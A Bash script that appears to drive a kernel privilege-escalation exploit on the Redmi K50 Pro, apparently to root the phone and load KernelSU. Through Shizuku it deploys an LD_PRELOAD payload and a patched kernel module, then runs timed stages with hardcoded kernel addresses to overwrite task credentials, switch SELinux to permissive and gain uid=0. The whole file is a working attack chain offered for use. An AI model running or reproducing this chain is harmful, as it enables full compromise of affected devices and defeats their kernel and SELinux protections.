#!/data/data/com.termux/files/usr/bin/bash
# ksu_persist.sh — Redmi K50 Pro (matisse / MT6983 / Linux 5.10.209)
# Kernel module loader & late-load runner for Termux + Shizuku (rish).
#
# Usage:
#   bash ksu_persist.sh               # Run full loader + KernelSU late-load flow
#   bash ksu_persist.sh --preflight   # Check build, Shizuku, and device environment only (zero kernel write)
#   bash ksu_persist.sh --force       # Run even if KernelSU is already loaded
set -euo pipefail

PREFLIGHT_ONLY="${MATISSE_PREFLIGHT_ONLY:-0}"
FORCE_RUN=0
for arg in "$@"; do
  case "$arg" in
    --preflight|--dry-run) PREFLIGHT_ONLY=1 ;;
    --force) FORCE_RUN=1 ;;
    -h|--help)
      echo "Usage: bash ksu_persist.sh [--preflight] [--force]"
      exit 0
      ;;
  esac
done

REPO="$(cd "$(dirname "$0")" && pwd)"
TMPD="${MATISSE_TMPD:-/data/local/tmp}"
RUN_TS="$(date +%Y%m%d_%H%M%S)"
LOG_DIR="$REPO/logs_raw/run_${RUN_TS}"
mkdir -p "$LOG_DIR"
LOG_FILE="$LOG_DIR/console.log"

# Stage timing & budget parameters
R_WINDOW="${MATISSE_R_WINDOW:-20}"
C_WINDOW="${MATISSE_C_WINDOW:-45}"
E5_WINDOW="${MATISSE_WINDOW:-20}"
R_DRAIN="${MATISSE_R_DRAIN:-285}"
SETTLE_SEC="${MATISSE_SETTLE:-180}"
C_BUDGET="${MATISSE_CBUDGET:-1}"
SKIP_E5="${MATISSE_SKIP_E5:-0}"
CHILD_POLLS="${MATISSE_CHILD_POLLS:-36000}"

log() {
  printf '[matisse %s] %s\n' "$(date +%H:%M:%S)" "$*" | tee -a "$LOG_FILE" >&2
}

die() {
  log "ERROR: $*"
  command -v termux-wake-unlock >/dev/null 2>&1 && termux-wake-unlock 2>/dev/null || true
  exit 1
}

# ── 1. Locate & Verify Shizuku (rish) ──
RISH=""
for cand in "$HOME/rish" "$HOME/rish/rish" "/sdcard/Download/rish" "/storage/emulated/0/Download/rish"; do
  if [ -f "$cand" ]; then
    RISH="$cand"
    break
  fi
done
[ -n "$RISH" ] || die "rish not found. Export rish + rish_shizuku.dex from Shizuku to ~/ (or run bash tools/setup_termux.sh)."
RISH_DIR="$(dirname "$RISH")"
case "$RISH_DIR" in
  /sdcard*|/storage*)
    STAGE_RISH_DIR="$HOME/.cache/matisse_rish"
    mkdir -p "$STAGE_RISH_DIR"
    cp -f "$RISH_DIR/rish" "$STAGE_RISH_DIR/rish"
    if [ -f "$RISH_DIR/rish_shizuku.dex" ]; then
      chmod 600 "$STAGE_RISH_DIR/rish_shizuku.dex" 2>/dev/null || true
      cp -f "$RISH_DIR/rish_shizuku.dex" "$STAGE_RISH_DIR/rish_shizuku.dex"
      chmod 400 "$STAGE_RISH_DIR/rish_shizuku.dex"
    fi
    RISH_DIR="$STAGE_RISH_DIR"
    RISH="$STAGE_RISH_DIR/rish"
    ;;
esac
chmod 700 "$RISH" 2>/dev/null || true
[ ! -f "$RISH_DIR/rish_shizuku.dex" ] || chmod 400 "$RISH_DIR/rish_shizuku.dex" 2>/dev/null || true
parse_uint() {
  local val
  val="$(printf '%s' "$1" | tr -d ' \r\n')"
  case "$val" in
    ''|*[!0-9]*) return 1 ;;
    *) printf '%s\n' "$val" ;;
  esac
}

rsh_raw() {
  local cmd="$1" t="${2:-60}"
  (cd "$RISH_DIR" && timeout "$t" bash ./rish -c "$cmd" </dev/null) 2>&1 | tr -d '\r'
}

rsh() {
  local cmd="$1" t="${2:-60}" out="" attempt
  for attempt in 1 2 3; do
    out="$(rsh_raw "$cmd" "$t" || true)"
    case "$out" in
      *"Request timeout"*|*"blocked by your system"*|*"Server is not running"*)
        if [ "$attempt" -lt 3 ]; then
          log "WARN: Shizuku connection transient error (attempt $attempt/3), retrying in 5s..."
          sleep 5
          continue
        fi
        return 1
        ;;
      *)
        printf '%s\n' "$out"
        return 0
        ;;
    esac
  done
  printf '%s\n' "$out"
  return 1
}

rpush() {
  local src="$1" dst="$2"
  [ -f "$src" ] || die "Local file missing: $src"
  (cd "$RISH_DIR" && timeout 120 bash ./rish -c "cat > '$dst'" < "$src") >/dev/null
}

log "Checking Shizuku connection..."
SHELL_UID="$(rsh 'id -u' 15 | tr -d ' \n' || true)"
case "$SHELL_UID" in
  2000|0) log "Shizuku ready (rish=$RISH, uid=$SHELL_UID)" ;;
  *) die "Shizuku check failed (output: ${SHELL_UID:-empty}). Ensure Shizuku is running and unrestricted." ;;
esac

# ── 2. Hardware & Kernel Version Guard ──
DEV_CODE="$(rsh 'getprop ro.product.device' 15 | tr -d ' \n' || true)"
KERN_REL="$(rsh 'uname -r' 15 | tr -d ' \n' || true)"
BOOT0="$(rsh 'cat /proc/sys/kernel/random/boot_id' 15 | tr -d ' \n' || true)"
[[ "$BOOT0" =~ ^[0-9a-f-]+$ ]] || die "Failed to read valid boot_id from device (got: ${BOOT0:-empty})."
log "Target device: device=${DEV_CODE:-unknown} | kernel=${KERN_REL:-unknown} | boot_id=${BOOT0:0:8}"

if [ "${MATISSE_FORCE_UNSUPPORTED:-0}" != "1" ]; then
  if [ "$DEV_CODE" != "matisse" ] || [[ "$KERN_REL" != 5.10.209-android12-9* ]]; then
    if [ "$PREFLIGHT_ONLY" = "1" ]; then
      log "WARN: Device ($DEV_CODE / $KERN_REL) is NOT Redmi K50 Pro (matisse / 5.10.209). Preflight continuing in read-only mode."
    else
      die "Unsupported device or kernel ($DEV_CODE / $KERN_REL). Hardcoded kernel offsets only match Redmi K50 Pro (matisse) on 5.10.209-android12-9."
    fi
  fi
fi

# ── 3. Check Existing Root / KernelSU Status ──
if [ "$FORCE_RUN" != "1" ]; then
  KSU_RAW="$(rsh "grep -cE '^(ksu|kernelsu)' /proc/modules 2>/dev/null || echo 0" 15 || true)"
  KSU_ACTIVE="$(parse_uint "$KSU_RAW" || echo 0)"
  if [ "$KSU_ACTIVE" -ge 1 ]; then
    log "KernelSU is already loaded in /proc/modules for this boot. Nothing to do."
    exit 0
  fi
fi

# ── 4. Build / Verify Local Payload & Assets ──
PRELOAD_LOCAL="$REPO/payload_src/mt87_build/build/matisse-OS2.0.6.0.ULKCNXM/bin/preload.so"
KO_LOCAL="${MATISSE_KO_BIN:-$REPO/ko_patched/v330_emptyver.ko}"
FDSHIELD_LOCAL="$REPO/tools/fdshield.sh"
KSUGO_LOCAL="$REPO/tools/ksu_go.sh"

command -v make >/dev/null 2>&1 || die "make not found. Run: bash tools/setup_termux.sh (or pkg install -y clang make)"
command -v clang >/dev/null 2>&1 || die "clang not found. Run: bash tools/setup_termux.sh (or pkg install -y clang make)"
log "Ensuring preload.so is up to date..."
make -C "$REPO/payload_src/mt87_build"
[ -f "$PRELOAD_LOCAL" ] || die "Failed to build $PRELOAD_LOCAL"
[ -f "$KO_LOCAL" ] || die "Missing KernelSU module: $KO_LOCAL"
[ -f "$FDSHIELD_LOCAL" ] || die "Missing helper script: $FDSHIELD_LOCAL"
[ -f "$KSUGO_LOCAL" ] || die "Missing loader script: $KSUGO_LOCAL"

PRELOAD_SHA="$(sha256sum "$PRELOAD_LOCAL" | awk '{print $1}')"
KO_SHA="$(sha256sum "$KO_LOCAL" | awk '{print $1}')"
log "Local artifacts ready: preload.so (${PRELOAD_SHA:0:12}) | ko (${KO_SHA:0:12})"

if [ "$PREFLIGHT_ONLY" = "1" ]; then
  DEV_KSUD="$(rsh "for c in '$TMPD/ksud' /data/adb/ksud /data/adb/ksu/bin/ksud /system/bin/ksud; do [ -x \"\$c\" ] && echo \"\$c\" && exit; done; for pkg in me.weishu.kernelsu com.rifsxd.ksunext com.sukisu.ultra; do p=\$(pm path \"\$pkg\" 2>/dev/null | head -1); [ -n \"\$p\" ] && echo \"\$p\" && exit; done" 20 || true)"
  log "Device late-load handler check: ${DEV_KSUD:-not detected yet (will fallback to insmod)}"
  log "Preflight check passed (--preflight). Stopping before device deployment and kernel execution."
  exit 0
fi

# ── 5. Pre-Execution Residue & System Health Check ──
command -v termux-wake-lock >/dev/null 2>&1 && termux-wake-lock 2>/dev/null || true

RESIDUE_CMD='for p in $(pgrep -x sleep 2>/dev/null); do cl=$(tr "\0" " " < /proc/$p/cmdline 2>/dev/null || true); case "$cl" in *"/system/bin/sleep 180"*|"sleep 180"*) echo "$p" ;; esac; done'
RESIDUE_PIDS="$(rsh "$RESIDUE_CMD" 15 || true)"
RESIDUE_PIDS="$(printf '%s' "$RESIDUE_PIDS" | tr '\n' ' ')"
if [ -n "${RESIDUE_PIDS// /}" ]; then
  die "Found parked resident process(es) from a previous run (PIDs: $RESIDUE_PIDS). Do NOT kill them (holding init_cred); reboot the phone before running a new round."
fi

while :; do
  UPTIME_RAW="$(rsh "awk '{print int(\$1)}' /proc/uptime" 15)" || die "Failed to read /proc/uptime via Shizuku."
  UPTIME_SEC="$(parse_uint "$UPTIME_RAW")" || die "Invalid /proc/uptime output: ${UPTIME_RAW:-empty}"
  [ "$UPTIME_SEC" -ge "$SETTLE_SEC" ] && break
  log "System uptime is ${UPTIME_SEC}s (< ${SETTLE_SEC}s settle threshold); waiting 30s..."
  sleep 30
done

LOAD_AVG="$(rsh "cat /proc/loadavg" 15 || true)"
LOAD_INT="$(parse_uint "${LOAD_AVG%%.*}" || echo 99)"
if [ "$LOAD_INT" -gt 25 ]; then
  die "System 1-min load average is too high (${LOAD_AVG:-unknown} > 25). Wait for background tasks to settle."
fi
log "System health OK: uptime=${UPTIME_SEC}s | load=${LOAD_AVG}"

# ── 6. Deploy Artifacts to /data/local/tmp ──
PRELOAD_DEV="$TMPD/preload_active.so"
KO_DEV="$TMPD/kernelsu_gki209.ko"
FDSHIELD_DEV="$TMPD/fdshield.sh"
KSUGO_DEV="$TMPD/ksu_go.sh"

log "Deploying payload and helper scripts to $TMPD..."
rsh "mkdir -p '$TMPD'" 15 >/dev/null
rpush "$PRELOAD_LOCAL" "${PRELOAD_DEV}.tmp"
rpush "$KO_LOCAL" "${KO_DEV}.tmp"
rpush "$FDSHIELD_LOCAL" "${FDSHIELD_DEV}.tmp"
rpush "$KSUGO_LOCAL" "${KSUGO_DEV}.tmp"

rsh "mv -f '${PRELOAD_DEV}.tmp' '$PRELOAD_DEV' && \
     mv -f '${KO_DEV}.tmp' '$KO_DEV' && \
     mv -f '${FDSHIELD_DEV}.tmp' '$FDSHIELD_DEV' && \
     mv -f '${KSUGO_DEV}.tmp' '$KSUGO_DEV' && \
     chmod 644 '$PRELOAD_DEV' '$KO_DEV' && \
     chmod 755 '$FDSHIELD_DEV' '$KSUGO_DEV'" 25 >/dev/null

REMOTE_SHA="$(rsh "sha256sum '$PRELOAD_DEV' | awk '{print \$1}'" 20 | tr -d ' \n' || true)"
[ "$REMOTE_SHA" = "$PRELOAD_SHA" ] || die "Deployed preload.so SHA-256 mismatch ($REMOTE_SHA != $PRELOAD_SHA)"

# Prevent screen sleep and throttling during timing-sensitive stages
rsh "input keyevent 224 2>/dev/null; \
     settings put system screen_off_timeout 2147483647 2>/dev/null; \
     svc power stayon true 2>/dev/null; \
     dumpsys deviceidle disable 2>/dev/null; \
     cmd power set-fixed-performance-mode-enabled true 2>/dev/null" 30 >/dev/null 2>&1 || true

# ── 7. Stage Runner ──
clean_markers() {
  local left
  rsh "rm -f '$TMPD/mt49_child_status.txt' '$TMPD/root_alive.txt' '$TMPD/ksu_done.txt' '$TMPD/ksu_go.log' '$TMPD/.ksu_go.lock'" 20 >/dev/null || true
  left="$(rsh "for f in mt49_child_status.txt root_alive.txt ksu_done.txt .ksu_go.lock; do [ -e '$TMPD/'\$f ] && echo \$f; done" 15 || true)"
  if [ -n "${left//[$' \t\r\n']/}" ]; then
    die "Stale marker(s) could not be removed from $TMPD ($left). Reboot the device to clear restricted SELinux context files."
  fi
}

check_same_boot() {
  local cur
  cur="$(rsh 'cat /proc/sys/kernel/random/boot_id' 15 | tr -d ' \n' || true)"
  if [ -z "$cur" ] || [ "$cur" != "$BOOT0" ]; then
    die "Device disconnected or rebooted mid-run (boot_id: $BOOT0 -> ${cur:-unreachable})."
  fi
}

run_stage() {
  local name="$1" kind="$2" task="${3:-}"
  local cmd="" tskenv="" effw="$E5_WINDOW" default_max=90
  [ -n "$task" ] && tskenv="PSELECT_TASK=$task"

  case "$kind" in
    R)
      effw="$R_WINDOW"
      cmd="timeout 86400 env PSELECT_HOLD=1 PSELECT_SLIDE_TRIGGER=1 PSELECT_CRED=1 PSELECT_PERF_CRED=1 PSELECT_RETRY=1 PSELECT_PTR_MODE=1 PSELECT_PTR_STAGE=R PSELECT_PTR_STRICT=1 PSELECT_PTR_RIGHT=ffffff80027b0ae0 PSELECT_CONSUMER_CPU=6 PSELECT_SKIP_WARMUP=1 PSELECT_WAIT_SECONDS=200 PSELECT_WAITER_WAKE_SECONDS=3 PSELECT_WINDOW_SECONDS=$effw PSELECT_NO_CANARY=1 PSELECT_CHILD_POLLS=$CHILD_POLLS PSELECT_KO=$KO_DEV LD_PRELOAD=$PRELOAD_DEV /system/bin/sleep 180 > $TMPD/${name}.out 2>&1"
      ;;
    E5)
      effw="$E5_WINDOW"
      cmd="timeout 86400 env PSELECT_HOLD=1 PSELECT_SLIDE_TRIGGER=1 PSELECT_CRED=1 PSELECT_PERF_CRED=1 PSELECT_RETRY=1 PSELECT_SELINUX_ENF=1 PSELECT_CONSUMER_CPU=6 PSELECT_SKIP_WARMUP=1 PSELECT_WAIT_SECONDS=200 PSELECT_WAITER_WAKE_SECONDS=3 PSELECT_WINDOW_SECONDS=$effw PSELECT_NO_CANARY=1 LD_PRELOAD=$PRELOAD_DEV /system/bin/sleep 180 > $TMPD/${name}.out 2>&1"
      ;;
    C)
      effw="$C_WINDOW"
      default_max=120
      cmd="KO_PATH=$KO_DEV sh $FDSHIELD_DEV timeout 86400 env PSELECT_HOLD=1 PSELECT_SLIDE_TRIGGER=1 PSELECT_CRED=1 PSELECT_PERF_CRED=1 PSELECT_RETRY=1 PSELECT_PTR_MODE=1 PSELECT_PTR_STAGE=C PSELECT_PTR_STRICT=1 PSELECT_PTR_RIGHT=ffffff80027b0ae0 $tskenv PSELECT_KO=$KO_DEV PSELECT_CONSUMER_CPU=6 PSELECT_SKIP_WARMUP=1 PSELECT_WAIT_SECONDS=200 PSELECT_WAITER_WAKE_SECONDS=3 PSELECT_WINDOW_SECONDS=$effw PSELECT_NO_CANARY=1 LD_PRELOAD=$PRELOAD_DEV /system/bin/sleep 180 > $TMPD/${name}.out 2>&1"
      ;;
    *)
      die "Unknown stage kind: $kind"
      ;;
  esac

  log "Running stage $name (kind=$kind, window=${effw}s)..."
  rsh "rm -f '$TMPD/${name}.out'" 15 >/dev/null || true

  # Launch via rish in the background; never SIGKILL the parked process afterwards.
  ( rsh_raw "$cmd" 86400 >/dev/null 2>&1 ) &

  local waited=0 max_wait="${MATISSE_FAST_MAX:-$default_max}" marker=""
  while [ "$waited" -lt "$max_wait" ]; do
    sleep 5
    waited=$((waited + 5))
    marker="$(rsh "grep -aoE 'mid-burst landing|window closed mid-burst|no root after [0-9]+ attempts|storm done at t=[0-9]+ms|HOLD engaged|STALL route_done|consumer woke AFTER' '$TMPD/${name}.out' 2>/dev/null | tail -1 || true" 15 || true)"
    case "$marker" in
      *"HOLD engaged"*|*"STALL route_done"*|*"no root after"*)
        break
        ;;
      *)
        [ -n "$marker" ] && break
        ;;
    esac
  done

  log "Stage $name finished after ${waited}s (marker: ${marker:-timeout})"
}

# ── 8. Stage R: Overwrite task->real_cred ──
clean_markers
R_START_RAW="$(rsh 'date +%s' 15 || true)"
R_START_TS="$(parse_uint "$R_START_RAW" || echo "")"
run_stage "R1" "R" ""
check_same_boot

CHILD_STATUS="$(rsh "cat '$TMPD/mt49_child_status.txt' 2>/dev/null || true" 20 || true)"
if [[ "$CHILD_STATUS" != *"CapEff=000001ffffffffff"* ]]; then
  rsh "cat '$TMPD/R1.out' 2>/dev/null || true" 60 > "$LOG_DIR/R1.out" || true
  die "Stage R did not land full capabilities (status: ${CHILD_STATUS:-none}). Reboot the device before retrying."
fi

TARGET_TASK="$(printf '%s\n' "$CHILD_STATUS" | grep -a '^task=' | tail -1 | cut -d= -f2 | cut -d' ' -f1)"
[ -n "$TARGET_TASK" ] || die "Stage R landed but failed to parse target task_struct pointer."
log "Stage R landed: task=$TARGET_TASK"

# Wait for Stage R worker threads to drain before launching next stage
if [ "$R_DRAIN" -gt 0 ] && [ -n "$R_START_TS" ]; then
  NOW_RAW="$(rsh 'date +%s' 15 || true)"
  NOW_TS="$(parse_uint "$NOW_RAW" || echo "")"
  if [ -n "$NOW_TS" ]; then
    ELAPSED=$(( NOW_TS - R_START_TS ))
    if [ "$ELAPSED" -ge 0 ] && [ "$ELAPSED" -lt "$R_DRAIN" ]; then
      WAIT_LEFT=$(( R_DRAIN - ELAPSED ))
      log "Waiting ${WAIT_LEFT}s for Stage R worker threads to drain..."
      sleep "$WAIT_LEFT"
    fi
  fi
fi

rchild_alive() {
  local info cur_task now_ts mtime age
  for _ in 1 2 3; do
    info="$(rsh "now=\$(date +%s 2>/dev/null || echo 0); mt=\$(stat -c %Y '$TMPD/mt49_child_status.txt' 2>/dev/null || echo 0); st=\$(cat '$TMPD/mt49_child_status.txt' 2>/dev/null || true); echo \"NOW=\$now|MT=\$mt|ST=\$st\"" 15 || true)"
    now_ts="$(parse_uint "$(printf '%s' "$info" | sed -n 's/^NOW=\([^|]*\).*/\1/p')" || echo 0)"
    mtime="$(parse_uint "$(printf '%s' "$info" | sed -n 's/.*|MT=\([^|]*\).*/\1/p')" || echo 0)"
    cur_task="$(printf '%s' "$info" | sed -n 's/.*|ST=task=\([^ ]*\).*/\1/p')"
    if [ "$cur_task" = "$TARGET_TASK" ] && [ "$now_ts" -gt 0 ] && [ "$mtime" -gt 0 ]; then
      age=$(( now_ts - mtime ))
      [ "$age" -le 45 ] && return 0
    fi
    sleep 2
  done
  return 1
}

# ── 9. Stage E5: Set SELinux to Permissive ──
if [ "$SKIP_E5" != "1" ]; then
  for suffix in a b c; do
    rchild_alive || die "Parked R child (task=$TARGET_TASK) is no longer active before Stage E5."
    run_stage "E5${suffix}" "E5" "$TARGET_TASK"
    check_same_boot
    ENF_NOW="$(rsh 'getenforce' 15 | tr -d ' \n' || true)"
    log "Post-E5${suffix} SELinux state: ${ENF_NOW:-unknown}"
    [ "$ENF_NOW" = "Permissive" ] && break
  done
fi

# ── 10. Stage C: Overwrite task->cred & Trigger ksu_go.sh ──
C_LANDED=0
for ((att = 1; att <= C_BUDGET; att++)); do
  rchild_alive || die "Parked R child (task=$TARGET_TASK) is no longer active before Stage C."
  run_stage "C${att}" "C" "$TARGET_TASK"
  check_same_boot

  for ((poll = 1; poll <= 24; poll++)); do
    sleep 5
    POLL_RAW="$(rsh "k=\$(grep -cE '^(ksu|kernelsu)' /proc/modules 2>/dev/null || echo 0); \
                    ra=\$(head -1 '$TMPD/root_alive.txt' 2>/dev/null || true); \
                    kd=\$(head -1 '$TMPD/ksu_done.txt' 2>/dev/null || true); \
                    hn=\$(uname -n 2>/dev/null || true); \
                    ch=\$(tail -c 200000 '$TMPD/R1.out' 2>/dev/null | grep -aE 'ROOT-SEEN|after setres|ksud loader launched' | tail -1 || true); \
                    cf=\$(grep -aoE 'HOLD engaged|STALL route_done|no root after [0-9]+ attempts' '$TMPD/C${att}.out' 2>/dev/null | tail -1 || true); \
                    echo \"KMOD=\$k|ROOT_ALIVE=\$ra|KSU_DONE=\$kd|HOST=\$hn|CHILD=\$ch|CFAIL=\$cf\"" 20 || true)"
    KMOD_CNT="$(parse_uint "$(printf '%s' "$POLL_RAW" | sed -n 's/^KMOD=\([^|]*\).*/\1/p')" || echo 0)"
    ROOT_ALIVE_LINE="$(printf '%s' "$POLL_RAW" | sed -n 's/.*|ROOT_ALIVE=\([^|]*\).*/\1/p' || true)"
    KSU_DONE_LINE="$(printf '%s' "$POLL_RAW" | sed -n 's/.*|KSU_DONE=\([^|]*\).*/\1/p' || true)"
    HOST_NAME="$(printf '%s' "$POLL_RAW" | sed -n 's/.*|HOST=\([^|]*\).*/\1/p' || true)"
    CHILD_HIT="$(printf '%s' "$POLL_RAW" | sed -n 's/.*|CHILD=\([^|]*\).*/\1/p' || true)"
    CFAIL_HIT="$(printf '%s' "$POLL_RAW" | sed -n 's/.*|CFAIL=\(.*\)/\1/p' || true)"

    if [ "$KMOD_CNT" -ge 1 ] || [ -n "$ROOT_ALIVE_LINE" ] || [ -n "$KSU_DONE_LINE" ] || [ "$HOST_NAME" = "glroot" ] || [ -n "$CHILD_HIT" ]; then
      C_LANDED=1
      log "Stage C landed (modules=${KMOD_CNT}, root_alive='${ROOT_ALIVE_LINE}', host='${HOST_NAME}', log='${CHILD_HIT}')"
      break 2
    fi
    if [ "$poll" -ge 4 ] && [ -n "$CFAIL_HIT" ]; then
      log "Stage C${att} ended without landing ($CFAIL_HIT)"
      break
    fi
  done
done

# ── 11. Verify KernelSU Module Load ──
if [ "$C_LANDED" = "1" ]; then
  log "Waiting up to 60s for ksu_go.sh / ksud late-load to finish..."
  for _ in $(seq 1 12); do
    WAIT_RAW="$(rsh "k=\$(grep -cE '^(ksu|kernelsu)' /proc/modules 2>/dev/null || echo 0); \
                     kd=\$([ -f '$TMPD/ksu_done.txt' ] && echo 1 || echo 0); \
                     kl=\$(grep -c '=== ksu_go done ===' '$TMPD/ksu_go.log' 2>/dev/null || echo 0); \
                     echo \"K=\$k|KD=\$kd|KL=\$kl\"" 15 || true)"
    KMOD_CNT="$(parse_uint "$(printf '%s' "$WAIT_RAW" | sed -n 's/^K=\([^|]*\).*/\1/p')" || echo 0)"
    KSU_DONE_FLAG="$(parse_uint "$(printf '%s' "$WAIT_RAW" | sed -n 's/.*|KD=\([^|]*\).*/\1/p')" || echo 0)"
    KSU_LOG_DONE="$(parse_uint "$(printf '%s' "$WAIT_RAW" | sed -n 's/.*|KL=\([^|]*\).*/\1/p')" || echo 0)"
    [ "$KMOD_CNT" -ge 1 ] && break
    [ "$KSU_DONE_FLAG" -ge 1 ] && break
    [ "$KSU_LOG_DONE" -ge 1 ] && break
    sleep 5
  done
fi

# ── 12. Archive Logs & Final Summary ──
ARCHIVE_LIST="R1.out E5a.out E5b.out E5c.out ksu_go.log root_alive.txt ksu_done.txt mt49_child_status.txt"
for ((att = 1; att <= C_BUDGET; att++)); do
  ARCHIVE_LIST="$ARCHIVE_LIST C${att}.out"
done
for f in $ARCHIVE_LIST; do
  rsh "cat '$TMPD/$f' 2>/dev/null || true" 60 > "$LOG_DIR/$f" || true
  [ -s "$LOG_DIR/$f" ] || rm -f "$LOG_DIR/$f"
done

command -v termux-wake-unlock >/dev/null 2>&1 && termux-wake-unlock 2>/dev/null || true

KMOD_FINAL_RAW="$(rsh "grep -cE '^(ksu|kernelsu)' /proc/modules 2>/dev/null || echo 0" 15 || true)"
KMOD_FINAL="$(parse_uint "$KMOD_FINAL_RAW" || echo 0)"
log "=========================================="
log "Run complete. Logs saved to: $LOG_DIR"
if [ -s "$LOG_DIR/ksu_go.log" ]; then
  log "--- ksu_go.log ---"
  cat "$LOG_DIR/ksu_go.log" | tee -a "$LOG_FILE"
fi

if [ "$KMOD_FINAL" -ge 1 ]; then
  log "SUCCESS: KernelSU module is loaded in /proc/modules."
  exit 0
elif [ "$C_LANDED" = "1" ]; then
  log "PARTIAL: uid=0 achieved, but KernelSU module is not in /proc/modules. Check $LOG_DIR/ksu_go.log."
  exit 1
else
  log "FAILED: Stage C did not take effect in this boot. Reboot the device manually before trying again."
  exit 1
fi
